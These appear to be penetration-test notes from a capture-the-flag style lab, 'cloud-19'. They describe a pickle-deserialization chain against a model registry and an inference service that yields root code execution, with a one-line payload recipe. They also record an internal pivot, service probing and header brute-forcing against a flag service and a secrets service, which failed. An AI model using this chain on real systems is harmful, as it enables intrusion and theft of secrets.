# cloud-19 assessment notes (intent 2)

## Services (host.docker.internal)
- 10630: Model Registry (Flask/Werkzeug 3.1.9, Python 3.11.13). Routes: `/`, GET/POST `/models`, GET `/models/<id>/download`. Note: "pickle scanning reports but does not block".
- 10720: Inference (Flask/Werkzeug). Routes: `/`, POST `/infer`. Note: "model loading is the product".
- 10721: front of internal "secrets" service (Werkzeug); GET `/secrets` -> 403 {"error":"unauthorized"}; everything else 404.

## Chain
POST /models {"content": base64(pickle)} -> stored; scan = static (no unpickle; sleep-payload did not delay) and does NOT block.
POST /infer {"model_id":"model-N"} -> inference fetches REGISTRY/models/<id>/download and pickle.loads -> RCE as root.
Payloads: content = b64(pickle protocol2 reduce eval(os.popen(cmd).read())).

## Internal pivot (via RCE, network 169.254.0.0/16)
- 169.254.0.1 gateway (publishes 10630/10720/10721), .2 flag svc, .10 registry, .20 inference, .40 secrets svc.
- flag svc .2:5000: GET /health -> {"flag_loaded":true,"mode":"header-secret","scenario":"cloud-19"}; GET/POST /flag -> 403 'access denied' (requires unknown header secret).
- secrets svc .40:5000: GET /secrets -> 403 (requires unknown token). Only route found.
- No seed models; no docker.sock; mount blocked (no CAP_SYS_ADMIN); device read blocked.
- Header/value brute force (~5000 combos) and proxy-header bypasses failed => secret not derivable from inference container.
